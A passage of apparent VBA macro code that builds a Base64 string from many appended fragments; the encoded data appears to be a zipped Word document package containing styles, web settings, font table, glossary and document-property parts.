    sBase64 = sBase64 & "QUIffbLqCwAA//8DAFBLAwQUAAYACAAAACEA/zFhgsYLAAD+cwAADwAAAHdvcmQv"
    sBase64 = sBase64 & "c3R5bGVzLnhtbLydW3PbuhHH3zvT78DRU/uQyPJFTjzHOeM4Se1pnOMTOc0zREIW"
    sBase64 = sBase64 & "apBQeYntfvoCICVBXoLiglu/2LrtDyD++C+xvEi//f6UyugXzwuhsvPR5O3BKOJZ"
    sBase64 = sBase64 & "rBKR3Z+Pftx9efNuFBUlyxImVcbPR8+8GP3+4a9/+e3xrCifJS8iDciKszQ+Hy3L"
    sBase64 = sBase64 & "cnU2HhfxkqeseKtWPNNvLlSeslI/ze/HKcsfqtWbWKUrVoq5kKJ8Hh8eHExHDSbv"
    sBase64 = sBase64 & "Q1GLhYj5JxVXKc9KGz/OudRElRVLsSrWtMc+tEeVJ6tcxbwo9EansualTGQbzOQY"
    sBase64 = sBase64 & "gFIR56pQi/Kt3pimRxalwycH9lEqt4ATHOAQAKYxf8Ix3jWMsY50OSLBcaYbjkgc"
    sBase64 = sBase64 & "TlhnHEBSoRCHR+t+mH8m3GEVSZkscbi1RmMTy0q2ZMVyl7iQOOKxQ6wnmFTxg8vk"
    sBase64 = sBase64 & "uEE72QCfU6NhGp9d32cqZ3OpSXpWRnpiRRZs/mp9zD/7kD/Z182wNA8W0jzQo/ZB"
    sBase64 = sBase64 & "WzdR8Se+YJUsC/M0v82bp80z+++LysoiejxjRSzEne6vbjQVuv2ri6wQI/0OZ0V5"
    sBase64 = sBase64 & "UQjW+ubSPGh9Jy5K5+WPIhGjsWnxgeeZfvsX0wN/WL9U/HfzwvH6lUvTqZ3XJMvu"
    sBase64 = sBase64 & "16/x7M2Pmds556W5bup8xPI3swsbODk+k+KelVWu85h5Zgl1usuTS739/KmsmDQf"
    sBase64 = sBase64 & "HjcDU/93hmv18pnt5YrFwnaKLUqus9pkemB6IIVJooen79ZPvldGS1aVqmnEAur/"
    sBase64 = sBase64 & "G+wYKKaTnU59szoD63f54queazyZlfqN85FtS7/44/o2FyrXWfZ89P598+KMp+JK"
    sBase64 = sBase64 & "JAnPnA9mS5Hwn0ue/Sh4sn39zy92IjcvxKrK9OOj06mdRbJIPj/FfGXyrn43Y0bT"
    sBase64 = sBase64 & "byZAmk9XYtu4Df/PGjZpZGuLX3Jmdj7R5CXCdh+FODQRhbO17czqxbbbT6EaOnqt"
    sBase64 = sBase64 & "ho5fq6GT12po+loNnb5WQ9bar9GQxfw/GxJZovcj9vOwGUDdx/G4Ec3xmA3N8XgJ"
    sBase64 = sBase64 & "zfFYBc3xOAHN8Ux0NMczj9EczzRFcEoV+2ahM9mPPLO9m7t/HxHG3b9LCOPu3wOE"
    sBase64 = sBase64 & "cfcn/DDu/vwext2fzsO4+7N3GHd/ssZz66VWdK1tlpWDXbZQqsxUySOz6B1MY5lm"
    sBase64 = sBase64 & "2Yqchmd2ejwn2UgCTJ3Zmh3xYFrM7PP9M8SaNHx/XprCMVKLaCHuTckzuOM8+8Wl"
    sBase64 = sBase64 & "WvGIJYnmEQJzrosyz4iEzOmcL3jOs5hTTmw6qKkEo6xK5wRzc8XuyVg8S4iHb00k"
    sBase64 = sBase64 & "SQqbCa3r56UxiSCY1CmLczW8a4qR5Yevohg+VgYSfayk5ESsbzRTzLKG1wYWM7w0"
    sBase64 = sBase64 & "sJjhlYHFDC8MHM2ohqihEY1UQyMasIZGNG71/KQat4ZGNG4NjWjcGtrwcbsTpbQp"
    sBase64 = sBase64 & "3l11TPofu7uUypxDGdyPmbjP7FHZwaTmmGl0y3J2n7PVMjJHtdux7jZj2/mokufo"
    sBase64 = sBase64 & "jmKftiFRrevtFDHHskVWDR/QHRqVuTY8IntteEQG2/CGW+xGL5PNAu2Kpp6ZVfOy"
    sBase64 = sBase64 & "1bSW1Mu0MyarekE73G2sHD7Dtgb4IvKCzAbtWIIZ/M0sZ42cFJlv28vhHduyhtvq"
    sBase64 = sBase64 & "ZVYi7V6DJOilOeFKk4avnlc812XZw2DSFyWleuQJHXFW5qqea67lD60kvSz/OV0t"
    sBase64 = sBase64 & "WSFsrbSD6L+rX199Ed2w1eANupVMZDS6fX6TMiEjuhXE1d3N1+hOrUyZaQaGBvhR"
    sBase64 = sBase64 & "laVKyZjNkcC//eTzv9N08EIXwdkz0dZeEB0esrBLQbCTqUkqISLpZabIBMk+1PL+"
    sBase64 = sBase64 & "yZ/niuUJDe025/X1KCUnIs5YuqoXHQTe0nnxUecfgtWQ5f2L5cIcF6Iy1R0JzDls"
    sBase64 = sBase64 & "WFTzf/N4eKr7piKSI0N/VKU9/miXujaaDjd8mbCDG75EsGrq3YOZvwQbu4MbvrE7"
    sBase64 = sBase64 & "OKqNvZSsKIT3FGowj2pz1zzq7R1e/DU8JVW+qCTdAK6BZCO4BpINoZJVmhWUW2x5"
    sBase64 = sBase64 & "hBtsedTbSzhlLI/gkJzl/SMXCZkYFkalhIVRyWBhVBpYGKkAw6/QcWDDL9NxYMOv"
    sBase64 = sBase64 & "1alhREsAB0Y1z0h3/0RneRwY1TyzMKp5ZmFU88zCqObZ0aeILxZ6EUy3i3GQVHPO"
    sBase64 = sBase64 & "QdLtaLKSpyuVs/yZCPlZ8ntGcIC0pt3mamHuhFFZfRE3AdIco5aEi+0aRyXyTz4n"
    sBase64 = sBase64 & "65phUfaL4Igok1IpomNr2x2Ojdy9dm1fmL0TZHAXbiWL+VLJhOeebfLH6np5Vt+W"
    sBase64 = sBase64 & "8bL7thu9Dnt+FffLMpotN0f7Xcz0YG/kumDfCdvfYNuYT5tbZFrDbngiqnTdUXgz"
    sBase64 = sBase64 & "xfSof7Cd0TvB69tuOoK3K4mdyJOekbDN6f7I7Sp5J/K0ZyRs813PSOvTncguP3xi"
    sBase64 = sBase64 & "+UPrRDjtmj+bGs8z+U67ZtEmuLXZrom0iWybgqdds2jHKtFFHJuzBVCdfp7xx/cz"
    sBase64 = sBase64 & "jz8e4yI/BWMnP6W3r/yILoN957+E2bNjkqZtb3P1BMj7dhHdK3P+Wan6uP3OCaf+"
    sBase64 = sBase64 & "N3Vd64VTVvColXPU/8TVTpbxj2PvdONH9M47fkTvBORH9MpE3nBUSvJTeucmP6J3"
    sBase64 = sBase64 & "kvIj0NkK7hFw2QrG47IVjA/JVpASkq0GrAL8iN7LAT8CbVSIQBt1wErBj0AZFYQH"
    sBase64 = sBase64 & "GRVS0EaFCLRRIQJtVLgAwxkVxuOMCuNDjAopIUaFFLRRIQJtVIhAGxUi0EaFCLRR"
    sBase64 = sBase64 & "A9f23vAgo0IK2qgQgTYqRKCNateLA4wK43FGhfEhRoWUEKNCCtqoEIE2KkSgjQoR"
    sBase64 = sBase64 & "aKNCBNqoEIEyKggPMiqkoI0KEWijQgTaqPWthuFGhfE4o8L4EKNCSohRIQVtVIhA"
    sBase64 = sBase64 & "GxUi0EaFCLRRIQJtVIhAGRWEBxkVUtBGhQi0USECbVR7snCAUWE8zqgwPsSokBJi"
    sBase64 = sBase64 & "VEhBGxUi0EaFCLRRIQJtVIhAGxUiUEYF4UFGhRS0USECbVSI6JqfzSlK32X2E/xR"
    sBase64 = sBase64 & "T+8V+/1PXTWd+u7eyu2ijvqj1r3ys/rfi/BRqYeo9cbDI1tv9IOIuRTKHqL2nFZ3"
    sBase64 = sBase64 & "ufaSCNSJzz8uu+/wcekDv3SpuRfCnjMF8OO+keCYynHXlHcjQZF33DXT3Uiw6jzu"
    sBase64 = sBase64 & "yr5uJNgNHnclXevL9UUpencEgrvSjBM88YR3ZWsnHA5xV452AuEId2VmJxAOcFc+"
    sBase64 = sBase64 & "dgJPIpOcX0af9Byn6eb6UkDomo4O4dRP6JqWUKt1OobG6Cuan9BXPT+hr4x+AkpP"
    sBase64 = sBase64 & "LwYvrB+FVtiPCpMa2gwrdbhR/QSs1JAQJDXAhEsNUcFSQ1SY1DAxYqWGBKzU4cnZ"
    sBase64 = sBase64 & "TwiSGmDCpYaoYKkhKkxquCvDSg0JWKkhASv1wB2yFxMuNUQFSw1RYVLDxR1WakjA"
    sBase64 = sBase64 & "Sg0JWKkhIUhqgAmXGqKCpYaoMKlBlYyWGhKwUkMCVmpICJIaYMKlhqhgqSGqS2p7"
    sBase64 = sBase64 & "FGVHapTCTjhuEeYE4nbITiAuOTuBAdWSEx1YLTmEwGoJarXWHFctuaL5CX3V8xP6"
    sBase64 = sBase64 & "yugnoPT0YvDC+lFohf2oMKlx1VKb1OFG9ROwUuOqJa/UuGqpU2pctdQpNa5a8kuN"
    sBase64 = sBase64 & "q5bapMZVS21ShydnPyFIaly11Ck1rlrqlBpXLfmlxlVLbVLjqqU2qXHVUpvUA3fI"
    sBase64 = sBase64 & "Xky41LhqqVNqXLXklxpXLbVJjauW2qTGVUttUuOqJa/UuGqpU2pctdQpNa5a8kuN"
    sBase64 = sBase64 & "q5bapMZVS21S46qlNqlx1ZJXaly11Ck1rlrqlBpXLd3oEEHwFVCzlOVlRPd9cVes"
    sBase64 = sBase64 & "WJZs+JcT/shyXij5iycR7aZ+RW3l+HHn568M2/4Uof58qcfMfAO6c7tSUn8DbAO0"
    sBase64 = sBase64 & "H7xONj9TZYJNT6Lm18Oal22Hm9O1dYs2EDYVL3VbcfPdVZ6mmu+g3dxEZb+B9mXD"
    sBase64 = sBase64 & "ni+qtR3ZTsD1p5sh3Y5X/bmd0ersd2kmfEefrSE6x6j2jK+D75sksK+Huj9zWf9k"
    sBase64 = sBase64 & "mn5wnSUa8Nj8XFjd0+SJ1Sj9/iWX8obVn1Yr/0clX5T1u5MD+5UFL96f19++543P"
    sBase64 = sBase64 & "bZr2Asa7namfNj/b5hnv+vv4m+sHvFPS5KKW4bYXswwd6W3f1o+KD/8DAAD//wMA"
    sBase64 = sBase64 & "UEsDBBQABgAIAAAAIQCEfzLSlQEAAGwEAAAUAAAAd29yZC93ZWJTZXR0aW5ncy54"
    sBase64 = sBase64 & "bWyc1M1O4zAQAOA7Eu8Q+U6dFqhQRMthUaVKCBCFB3DtSWJheyKPS9t9+p2EtgRx"
    sBase64 = sBase64 & "IXuJJ57MF/8lt3c777IPiGQxzMR4lIsMgkZjQzUTb6+LixuRUVLBKIcBZmIPJO7m"
    sBase64 = sBase64 & "52e322IL6xWkxE9SxkqgwuuZqFNqCilJ1+AVjbCBwMkSo1eJb2MlvYrvm+ZCo29U"
    sBase64 = sBase64 & "smvrbNrLSZ5PxYGJv1GwLK2Ge9QbDyF19TKCYxED1baho7b9jbbFaJqIGoh4Pt59"
    sBase64 = sBase64 & "el7ZcGLGVz8gb3VEwjKNeDKHEXUUl4/zLvLuC7geBkx+AFMNu2HGzcGQXNl3rBnm"
    sBase64 = sBase64 & "TE+ONT3n/wbTA8xmEDG5PI6jbdrynkUmmXoYd9wj2daqpGpF9XexdMPEq574ecAc"
    sBase64 = sBase64 & "6ve+CcMW7foE7n27h14XyypgVGvHEp/KjA9W1sHtlfenbboQdl1/uyyHoHRtwKs2"
    sBase64 = sBase64 & "5+/X4COmF3D7p/BntZKnrqdYqWD/wjIs0BmIX5k3ggcM1cI6eFQeqMs0dgeOniEu"
    sBase64 = sBase64 & "g+b3FB+KlywXnJPf/hHzfwAAAP//AwBQSwMEFAAGAAgAAAAhAPxwGsYOAgAAJwcA"
    sBase64 = sBase64 & "ABIAAAB3b3JkL2ZvbnRUYWJsZS54bWzkk9tuozAQhu9X6jsg3zcYcmgaNanabSPt"
    sBase64 = sBase64 & "zV6s2gdwjAlWfUAeJyRvv2NDUqpotWFvFyQY/mE+eX6PHx4PWiV74UBasyTZiJJE"
    sBase64 = sBase64 & "GG4LabZL8v62vp2TBDwzBVPWiCU5CiCPq5tvD82itMZDgvUGFpovSeV9vUhT4JXQ"
    sBase64 = sBase64 & "DEa2FgaTpXWaefx021Qz97Grb7nVNfNyI5X0xzSndEY6jLuGYstScvFi+U4L42N9"
    sBase64 = sBase64 & "6oRCojVQyRpOtOYaWmNdUTvLBQD2rFXL00yaMyabXIC05M6CLf0Im+lWFFFYntEY"
    sBase64 = sBase64 & "afUJmA4D5BeAGReHYYx5x0ixss+RxTDO7MyRRY/zb4vpAYrdIEQ+Pq0jvEJ5jwWF"
    sBase64 = sBase64 & "L6phuNMepaGWeVYxqL4SSzWMOOkR2wFTln/0mWKYadMz8KjDHmq++LE11rGNQhJO"
    sBase64 = sBase64 & "ZYKDlURweOL+hFcMxSHqwZYuKFUI0LVVd3KTZmGYRtBT7S1EuWbGgsgws2fYPJr0"
    sBase64 = sBase64 & "TCmd0GBXe09IGn7kFXMgAqL9kbZyybRUx5MKjQRoE7X0vDrpe+ZkaKFNgdxiYgcb"
    sBase64 = sBase64 & "uiR48ijN53ekVbJAjte4U/KzQjtl/FXhkRM/s/t1p3xy4jrTtv8LH96kFpD8FE3y"
    sBase64 = sBase64 & "y2pm/uBITmd0TKfoyhTj8SBHXOQOceQ1GPK6jp20jnxH5W4+fb5w5P7vjrSc6x2J"
    sBase64 = sBase64 & "k5G8SKgVO/6PE9IFsPoNAAD//wMAUEsDBBQABgAIAAAAIQB9IVTUHAwAAP10AAAY"
    sBase64 = sBase64 & "AAAAd29yZC9nbG9zc2FyeS9zdHlsZXMueG1svJ1dc9u6EYbvO9P/wNFVe5HIsmU5"
    sBase64 = sBase64 & "8RznjOPYtadxjk/kNNcQCUmoSULlR2z31xcAKQnSEhQX3PrGlijuQxAv3iWWH9Jv"
    sBase64 = sBase64 & "v78kcfCLZ7mQ6cVg9P5oEPA0lJFIFxeDH4837z4MgrxgacRimfKLwSvPB79/+utf"
    sBase64 = sBase64 & "fns+z4vXmOeBAqT5eRJeDJZFsTofDvNwyROWv5crnqoP5zJLWKHeZothwrKncvUu"
    sBase64 = sBase64 & "lMmKFWImYlG8Do+PjiaDGpN1ocj5XIT8iwzLhKeFiR9mPFZEmeZLscrXtOcutGeZ"
    sBase64 = sBase64 & "RatMhjzP1U4nccVLmEg3mNEYgBIRZjKX8+K92pm6RQalwkdH5lUSbwGnOMAxAExC"
    sBase64 = sBase64 & "/oJjfKgZQxVpc0SE40w2HBFZHL/GWICoRCGOT9bt0P90uMXKoyJa4nBrjYY6lhVs"
    sBase64 = sBase64 & "yfLlLnEe44hji1gNsFiGTzaT4zrtdAN8TbSGSXh+t0hlxmaxIqlRGaiBFRiw/qv0"
    sBase64 = sBase64 & "0f/MS/5ilutuqV/MY/1C9donZd1Ihl/4nJVxkeu32UNWv63fmX83Mi3y4Pmc5aEQ"
    sBase64 = sBase64 & "j6q9aqOJUNu/vUxzMVCfcJYXl7lg9ofX9TL9+VKv2BgZ5oW1+LOIxGCoN/rEs1R9"
    sBase64 = sBase64 & "/Iupvj+uFuX/3SwYr5dc6XbtLItZulgv4+m7H1O7fdaimdrUxYBl76aXJnA0Po/F"
    sBase64 = sBase64 & "ghVlplKZfmcIVcbLoivVBfylKFmsVx7WfVP9t3pstf/OtHLFQmEaxeYFV4ltNDnS"
    sBase64 = sBase64 & "LYiFzqPHZx/Wb76XWk5WFrLeiAFU/zfYIRBN5TuV/aZVElaf8vlXNdx4NC3UBxcD"
    sBase64 = sBase64 & "sy218MfdQyZkphLtxeDjx3rhlCfiVkQRT60V06WI+M8lT3/kPNou//PGjOV6QSjL"
    sBase64 = sBase64 & "VL0+OZuYgRTn0fVLyFc69apPU6Y1/aYDYr12KbYbN+H/WcNGtWxN8UvO9PEnGO0j"
    sBase64 = sBase64 & "TPNRiGMdkVt728ws9/bdrIXa0MlbbWj8Vhs6fasNTd5qQ2dvtSFj7bfYkMH8Pzck"
    sBase64 = sBase64 & "0kgdSsz6cDOAeojjcCOa4zAbmuPwEprjsAqa43ACmuMY6GiOYxyjOY5hiuAUMnSN"
    sBase64 = sBase64 & "QmuwnzhGezv38DHCj3v4kODHPXwE8OMeTvh+3MP53Y97OJ37cQ9nbz/u4WSN51ZT"
    sBase64 = sBase64 & "reBO2SwtertsLmWRyoIHetLbm8ZSxTJFOQ1PH/R4RrKTBJgqs9UH4t60kJn3h0eI"
    sBase64 = sBase64 & "Man/8bzQtWMg58FcLHTJ07vhPP3FY7niAYsixSMEZlwVZY4e8RnTGZ/zjKchpxzY"
    sBase64 = sBase64 & "dFBdCQZpmcwIxuaKLchYPI2Iu29NJEkKmwGt6uelNokgGNQJCzPZv2mSkeWHryLv"
    sBase64 = sBase64 & "31caEnwu45gTsb7RDDHD6l8bGEz/0sBg+lcGBtO/MLA0o+qimkbUUzWNqMNqGlG/"
    sBase64 = sBase64 & "VeOTqt9qGlG/1TSifqtp/fvtURSxSfH2rGPU/dzdVSz1ZZTe7ZiKRWrOyvYm1edM"
    sBase64 = sBase64 & "gweWsUXGVstAn9huxtr7jN3OZxm9Bo8Ux7QNiWpeb4aIPpct0rJ/h+7QqMy14RHZ"
    sBase64 = sBase64 & "a8MjMtiG199i92qarCdotzT1zLScFY2mNaROpp2yuKwmtP3dxor+I2xrgBuR5WQ2"
    sBase64 = sBase64 & "aMYSjOBvejqr5aTIfNtW9m/YltXfVvtZibR5NZKglfqaK00avn1d8UyVZU+9STcy"
    sBase64 = sBase64 & "juUzj+iI0yKT1VizLX9sJOlk+etktWS5MLXSDqL7oX59A0Zwz1a9d+ghZiKl0e36"
    sBase64 = sBase64 & "XcJEHNDNIG4f778Gj3Kly0zdMTTAz7IoZELGrM8E/u0nn/2dpoGXqghOX4n29pLo"
    sBase64 = sBase64 & "9JCBXQmCg0xFkhERSU0zRSpIjqGG90/+OpMsi2hoDxmvbkkpOBFxypJVNekg8JbK"
    sBase64 = sBase64 & "i88q/xDMhgzvXywT+rwQlakeSWDWacO8nP2bh/1T3TcZkJwZ+qMszPlHM9U10XS4"
    sBase64 = sBase64 & "/tOEHVz/KYJRUx0e9Pgl2NkdXP+d3cFR7exVzPJcOC+hevOodnfNo97f/sVfzZOx"
    sBase64 = sBase64 & "zOZlTNeBayBZD66BZF0o4zJJc8o9NjzCHTY86v0lHDKGR3BKzvD+kYmITAwDo1LC"
    sBase64 = sBase64 & "wKhkMDAqDQyMVID+d+hYsP636Viw/vfqVDCiKYAFoxpnpId/oqs8FoxqnBkY1Tgz"
    sBase64 = sBase64 & "MKpxZmBU4+zkS8DnczUJpjvEWEiqMWch6Q40acGTlcxY9kqEvI75ghGcIK1oD5mc"
    sBase64 = sBase64 & "64dhZFrdxE2A1OeoY8LJdoWjEvknn5E1TbMo20VwRpTFsZRE59a2BxwTuXvv2qEw"
    sBase64 = sBase64 & "8yRI7yY8xCzkSxlHPHPskztW1cvT6rGM/eabZnQ67flVLJZFMF1uzvbbmMnRwch1"
    sBase64 = sBase64 & "wb4TdniDTX0+qR+RaQy755Eok3VD4cMUk5PuwWZE7wSvH7tpCd7OJHYiTztGwm1O"
    sBase64 = sBase64 & "DkduZ8k7kWcdI+E2P3SMND7diWzzwxeWPTUOhLO28bOp8RyD76xtFG2CGzfbNpA2"
    sBase64 = sBase64 & "kU1D8KxtFO1YJbgMQ321AKrTzTPu+G7mccdjXOSmYOzkpnT2lRvRZrDv/JfQR3ZM"
    sBase64 = sBase64 & "0jTb29w9AfK+mUR3ypx/lrI6b79zwan7Q113auKU5jxo5Jx0v3C1k2Xc/dg53bgR"
    sBase64 = sBase64 & "nfOOG9E5AbkRnTKRMxyVktyUzrnJjeicpNwIdLaCRwRctoLxuGwF432yFaT4ZKse"
    sBase64 = sBase64 & "swA3ovN0wI1AGxUi0EbtMVNwI1BGBeFeRoUUtFEhAm1UiEAbFU7AcEaF8Tijwngf"
    sBase64 = sBase64 & "o0KKj1EhBW1UiEAbFSLQRoUItFEhAm1Uz7m9M9zLqJCCNipEoI0KEWijmvliD6PC"
    sBase64 = sBase64 & "eJxRYbyPUSHFx6iQgjYqRKCNChFoo0IE2qgQgTYqRKCMCsK9jAopaKNCBNqoEIE2"
    sBase64 = sBase64 & "avWoob9RYTzOqDDex6iQ4mNUSEEbFSLQRoUItFEhAm1UiEAbFSJQRgXhXkaFFLRR"
    sBase64 = sBase64 & "IQJtVIhAG9VcLOxhVBiPMyqM9zEqpPgYFVLQRoUItFEhAm1UiEAbFSLQRoUIlFFB"
    sBase64 = sBase64 & "uJdRIQVtVIhAGxUi2sZnfYnSdZv9CH/W03nHfvdLV3WjvtuPctuok+6odavcrO7P"
    sBase64 = sBase64 & "InyW8ilofPDwxNQb3SBiFgtpTlE7LqvbXHNLBOrC5x9X7U/42PSeX7pUPwthrpkC"
    sBase64 = sBase64 & "+LhrJDinMm4b8nYkKPLGbSPdjgSzznFb9rUjwWFw3JZ0jS/XN6WowxEIbkszVvDI"
    sBase64 = sBase64 & "Ed6Wra1w2MVtOdoKhD3clpmtQNjBbfnYCjwNdHLejz7t2E+Tzf2lgNA2HC3CmZvQ"
    sBase64 = sBase64 & "NiyhVut0DI3RVTQ3oat6bkJXGd0ElJ5ODF5YNwqtsBvlJzW0GVZqf6O6CVipIcFL"
    sBase64 = sBase64 & "aoDxlxqivKWGKD+pYWLESg0JWKn9k7Ob4CU1wPhLDVHeUkOUn9TwUIaVGhKwUkMC"
    sBase64 = sBase64 & "VuqeB2Qnxl9qiPKWGqL8pIaTO6zUkICVGhKwUkOCl9QA4y81RHlLDVF+UoMqGS01"
    sBase64 = sBase64 & "JGClhgSs1JDgJTXA+EsNUd5SQ1Sb1OYsyo7UKIWtcNwkzArEHZCtQFxytgI9qiUr"
    sBase64 = sBase64 & "2rNasgie1RLUaq05rlqyRXMTuqrnJnSV0U1A6enE4IV1o9AKu1F+UuOqpSap/Y3q"
    sBase64 = sBase64 & "JmClxlVLTqlx1VKr1LhqqVVqXLXklhpXLTVJjauWmqT2T85ugpfUuGqpVWpctdQq"
    sBase64 = sBase64 & "Na5ackuNq5aapMZVS01S46qlJql7HpCdGH+pcdVSq9S4asktNa5aapIaVy01SY2r"
    sBase64 = sBase64 & "lpqkxlVLTqlx1VKr1LhqqVVqXLXklhpXLTVJjauWmqTGVUtNUuOqJafUuGqpVWpc"
    sBase64 = sBase64 & "tdQqNa5aulchguAroKYJy4qA7vviblm+LFj/Lyf8kWY8l/EvHgW0u/oVtZfD552f"
    sBase64 = sBase64 & "v9Js82uEav1C9Zn+BnTrcaWo+gbYGmhWvIs2P1Olg3VLgvrXw+rFpsH15VrzOstV"
    sBase64 = sBase64 & "TV2vc3Q0Ho1vjq+rtfZ/MC3MLwaPIuF58I0/B99lwtJqxe1PmZ0cn9VOt3/MbL3U"
    sBase64 = sBase64 & "+qEx01q4f+FS7WBYf2GWY//qL77dPLllvvZ2f28d345rmrYd9eu1ax23IlXr7UhU"
    sBase64 = sBase64 & "td/R7kK7rKXNxoWtwlRGdTXwY515DrVQtWcWV7KpF3epVva5/o2yqqXRC6tQ6vMr"
    sBase64 = sBase64 & "Hsf3rFpbrtyrxnxeVJ+Ojsz3JOx9Pqu+8s8Zn5ljgxMw3G1M9bZ9nFQ/AlDftOD0"
    sBase64 = sBase64 & "gU6ADd1t7qDp29Putu14NCxz1TXGzvvtuywLeSWzTH9h2n4j7c9aXbptxvpV/ul/"
    sBase64 = sBase64 & "AAAA//8DAFBLAwQUAAYACAAAACEAJt76SG8BAAAtBAAAHQAAAHdvcmQvZ2xvc3Nh"
    sBase64 = sBase64 & "cnkvd2ViU2V0dGluZ3MueG1snNPdbsIgFADg+yV7h4Z7pTo1S2M1WRaX3SxLtj0A"
    sBase64 = sBase64 & "wqklAqcBXHVPP6jV1Xhjd1MO0PPl8Ddf7rVKvsE6iSYno2FKEjAchTSbnHx9rgaP"
    sBase64 = sBase64 & "JHGeGcEUGsjJARxZLu7v5nVWw/oDvA9/uiQoxmWa56T0vsoodbwEzdwQKzBhskCr"
    sBase64 = sBase64 & "mQ9du6Ga2e2uGnDUFfNyLZX0BzpO0xlpGXuLgkUhOTwj32kwvsmnFlQQ0bhSVu6k"
    sBase64 = sBase64 & "1bdoNVpRWeTgXFiPVkdPM2nOzGhyBWnJLTos/DAspq2ooUL6KG0irf6AaT9gfAXM"
    sBase64 = sBase64 & "OOz7GY+tQUNm15GinzM7O1J0nP8V0wHErhcxfjjVEZuY3rGc8KLsx53OiMZc5lnJ"
    sBase64 = sBase64 & "XHkpFqqfOOmIxwumkG+7JvTbtOkZPOh4hppnrxuDlq1VkMKtTMLFSho4fsP5xKYJ"
    sBase64 = sBase64 & "Yd+Mx21pg0LFIOzaIrxfrLzU8gdWaJ8s1g4sjcNMKazf315Ch1488sUvAAAA//8D"
    sBase64 = sBase64 & "AFBLAwQUAAYACAAAACEAXQi2+2ECAADeCAAAGwAAAHdvcmQvZ2xvc3NhcnkvZm9u"
    sBase64 = sBase64 & "dFRhYmxlLnhtbOyVyW7bMBCG7wX6DoLusSh5iWPECZrGBnLpoXHQM0NRFhsuAofy"
    sBase64 = sBase64 & "8vblIjky7LRWzpUBi/qp+TDzzxC6vd8JHm2oBqbkPE4HKI6oJCpncj2PX1bLq2kc"
    sBase64 = sBase64 & "gcEyx1xJOo/3FOL7u69fbrezQkkDkY2XMBNkHpfGVLMkAVJSgWGgKirtZqG0wMY+"
    sBase64 = sBase64 & "6nUisH6rqyuiRIUNe2WcmX2SITSJG4y+hKKKghH6qEgtqDQ+PtGUW6KSULIKWtr2"
    sBase64 = sBase64 & "EtpW6bzSilAAW7PggScwkwdMOjoBCUa0AlWYgS2mycijbHiK/Erwd8C4HyA7AUwI"
    sBase64 = sBase64 & "3fVjTBtGYiO7HJb340wOHJZ3OJ9LpgPI616IbNjm4W4uvMOC3ORlP1zbo8TFYoNL"
    sBase64 = sBase64 & "DOUxseD9iKMOMQwYV+Sty6T9TBsfgHvheijI7Gktlcav3JLsVEZ2sCIPdv+2P+7m"
    sBase64 = sBase64 & "l3TndWdLsyi4W1jX7pqTG21nEgsL+lYZBV6usFRAU7uzwbZ4a9IDQmiEnF3hN4oT"
    sBase64 = sBase64 & "9yIpsQbqEOFFFOQCC8b3rQpbBhA2KmZI2eobrJkrIWwBW9uNGl7RPLYnD6Fseh0H"
    sBase64 = sBase64 & "JXVkfw0bJTsoqFGGxwrxHP+Y3iwb5Z3j80xC/Sc+rJigEP2g2+inElh+4EiGJmiI"
    sBase64 = sBase64 & "xtaVsV0PezmiPbePIwtnyGLpKwmOfLfK9XT8cOLIzb8dCZzLHfGTET0yqDje/5+Q"
    sBase64 = sBase64 & "+JmuFY1enqKFUL/Zh4a4wXCWBFuGnxsQqcxK13S1r+ipQTktcM3N33L9ZT9m7iN+"
    sBase64 = sBase64 & "/mSP23Lfr/NpZufSxLVRvdrWbUBoW3qsXNi26bHyUduaBdz9AQAA//8DAFBLAwQU"
    sBase64 = sBase64 & "AAYACAAAACEAh/WpsXYBAADzAgAAEQAIAWRvY1Byb3BzL2NvcmUueG1sIKIEASig"
    sBase64 = sBase64 & "AAEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAhJLfa8IwEIDfB/sfSt5rmhZkK7WCGz5NGMyxsbcs"
    sBase64 = sBase64 & "OTWz+UESrf73S1utKwp7u8t99/V6STE9yCrag3VCqwkiowRFoJjmQq0n6H05jx9Q"
    sBase64 = sBase64 & "5DxVnFZawQQdwaFpeX9XMJMzbeHVagPWC3BRMCmXMzNBG+9NjrFjG5DUjQKhQnGl"
    sBase64 = sBase64 & "raQ+pHaNDWVbugacJskYS/CUU09xI4xNb0QnJWe90uxs1Qo4w1CBBOUdJiOCL6wH"
    sBase64 = sBase64 & "K93Nhrbyh5TCHw3cRM/Fnj440YN1XY/qrEXD/AR/Ll7e2l+NhWp2xQCVBWe5F76C"
    sBase64 = sBase64 & "ssCXMERu9/0DzHfHfRJiZoF6bcs3IUGraLZTwblvsXOpWfoWjrW23AXBIAsYB8es"
    sBase64 = sBase64 & "MD5cZacfHAS6os4vwt2uBPDZ8epL10TTZGEvmtdRpi3Rp8Vp1d10wKOworxb6Lny"
    sBase64 = sBase64 & "kT09L+eoTJN0HBMSk8clSfMsyZPkqxlw0H8RytMA/xrTOMmWJAu6ofEs6HY0fKbl"
    sBase64 = sBase64 & "LwAAAP//AwBQSwMEFAAGAAgAAAAhACEYr1lrAQAAxQIAABAACAFkb2NQcm9wcy9h"
    sBase64 = sBase64 & "cHAueG1sIKIEASigAAEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
